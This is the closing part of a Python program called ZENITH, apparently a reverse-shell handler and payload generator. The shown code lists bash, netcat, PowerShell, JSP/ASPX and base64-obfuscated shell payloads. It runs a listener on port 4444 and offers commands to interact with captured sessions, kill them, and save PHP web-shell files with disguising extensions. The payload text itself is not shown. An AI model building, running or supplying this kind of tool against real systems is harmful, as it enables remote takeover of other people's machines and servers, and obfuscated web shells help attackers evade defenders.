║  {self.colors.DIM}Bash: bash, bash_udp, bash_nc, bash_socat{self.colors.RESET}
║  {self.colors.DIM}Netcat: nc_linux, nc_windows{self.colors.RESET}
║  {self.colors.DIM}Web: powershell, jsp, aspx{self.colors.RESET}
║  {self.colors.DIM}Scripts: perl, ruby, nodejs, lua, awk{self.colors.RESET}
║  {self.colors.DIM}Obfuscated: base64_bash, base64_python, base64_nc{self.colors.RESET}
╚════════════════════════════════════════════════════════════════════════╝
        """)
    
    # ============================================================
    # MAIN EVENT LOOP
    # ============================================================
    
    def run(self):
        """Main ZENITH event loop"""
        print(BANNER)
        self.log("ZENITH started - Professional Edition v" + VERSION)
        
        # Get port
        port_input = input(f"{self.colors.CYAN}[?] Listening port [default 4444]: {self.colors.RESET}").strip()
        self.port = int(port_input) if port_input.isdigit() else 4444
        
        # Start listener in background thread
        listener_thread = threading.Thread(target=self.start_listener, args=(self.port,), daemon=True)
        listener_thread.start()
        
        time.sleep(0.5)
        self.show_help()
        
        # Main command loop
        while self.running:
            try:
                cmd = input(f"\n{self.colors.CYAN}zenith> {self.colors.RESET}").strip().lower()
                
                if not cmd:
                    continue
                
                if cmd in ['exit', 'quit', 'q']:
                    self.print_status("Shutting down...", "WARNING")
                    self.running = False
                    break
                
                elif cmd == 'help':
                    self.show_help()
                
                elif cmd == 'payloads':
                    interfaces = self.get_interfaces()
                    ip = interfaces[0]['ip'] if interfaces else '127.0.0.1'
                    self.show_payloads(ip)
                
                elif cmd.startswith('save '):
                    self._handle_save_command(cmd)
                
                elif cmd.startswith('saveall '):
                    self._handle_saveall_command(cmd)
                
                elif cmd == 'sessions':
                    self.list_sessions()
                
                elif cmd.startswith('interact '):
                    parts = cmd.split()
                    if len(parts) >= 2:
                        self.interact(parts[1])
                    else:
                        self.print_status("Usage: interact <session_id>", "WARNING")
                
                elif cmd.startswith('kill '):
                    parts = cmd.split()
                    if len(parts) >= 2:
                        self.kill_session(parts[1])
                    else:
                        self.print_status("Usage: kill <session_id>", "WARNING")
                
                elif cmd == 'killport':
                    self.kill_port()
                
                elif cmd == 'clear':
                    os.system('clear')
                
                else:
                    self.print_status(f"Unknown command: {cmd}", "WARNING")
                    self.print_status("Type 'help' for available commands", "INFO")
                    
            except KeyboardInterrupt:
                self.print_status("Use 'exit' to quit ZENITH", "WARNING")
                continue
            except Exception as e:
                self.print_status(f"Error: {e}", "ERROR")
                self.log(f"Error in main loop: {e}", "ERROR")
        
        # Cleanup
        self.running = False
        for session_id in list(self.sessions.keys()):
            self.kill_session(session_id)
        
        print(f"\n{self.colors.GREEN}[+] Goodbye!{self.colors.RESET}\n")
        self.log("ZENITH stopped")
        self.logger.close()
    
    def _handle_save_command(self, cmd):
        """Handle 'save' command"""
        parts = cmd.split()
        if len(parts) >= 4:
            lang = parts[1]
            ip = parts[2]
            try:
                port = int(parts[3])
            except ValueError:
                self.print_status("Invalid port number", "ERROR")
                return
            ext = parts[4] if len(parts) >= 5 else ''
            self.save_payload(lang, ip, port, ext)
        else:
            self.print_status("Usage: save <language> <ip> <port> [extension]", "WARNING")
            self.print_status("Example: save php_system 192.168.1.100 4444 phtml", "INFO")
    
    def _handle_saveall_command(self, cmd):
        """Handle 'saveall' command"""
        parts = cmd.split()
        if len(parts) >= 3:
            ip = parts[1]
            try:
                port = int(parts[2])
            except ValueError:
                self.print_status("Invalid port number", "ERROR")
                return
            self.save_all_php(ip, port)
        else:
            self.print_status("Usage: saveall <ip> <port>", "WARNING")
            self.print_status("Example: saveall 192.168.1.100 4444", "INFO")

# ============================================================
# ENTRY POINT & SIGNAL HANDLING
# ============================================================

def signal_handler(sig, frame):
    """Handle Ctrl+C gracefully"""
    print(f"\n{Colors.YELLOW}[!] Received interrupt signal...{Colors.RESET}")
    sys.exit(0)

def main():
    """Main entry point"""
    signal.signal(signal.SIGINT, signal_handler)
    
    try:
        zenith = Zenith()
        zenith.run()
    except KeyboardInterrupt:
        print(f"\n{Colors.YELLOW}[!] Interrupted by user{Colors.RESET}")
        sys.exit(0)
    except Exception as e:
        print(f"{Colors.RED}[-] Critical error: {e}{Colors.RESET}")
        traceback.print_exc()
        sys.exit(1)

if __name__ == "__main__":
    main()